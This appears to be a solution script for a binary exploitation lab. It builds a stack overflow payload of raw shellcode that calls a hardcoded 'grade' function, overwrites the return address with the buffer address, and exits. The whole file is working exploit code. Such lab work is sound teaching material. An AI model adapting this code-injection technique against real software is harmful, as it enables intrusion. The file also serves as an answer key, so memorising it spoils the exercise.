import struct
import sys

def p64(value):
    return struct.pack("<Q", value)


BUF = 0x721000800FD0      
GRADE_EVAL = 0x401A87     
STUB = BUF + 0x20         

code = bytes([
    0x6A, 0x04,                  
    0x5F,                        
    0xB8, 0x87, 0x1A, 0x40, 0x00,
    0xFF, 0xD0,                  
    0xEB, 0x14,                  
])

payload = code + b"\x90" * (0x18 - len(code))   
payload += p64(BUF)
payload += bytes([
    0xB8, 0x3C, 0x00, 0x00, 0x00,  
    0x31, 0xFF,                    
    0x0F, 0x05,                    
])
payload += b"\n"

sys.stdout.buffer.write(payload)
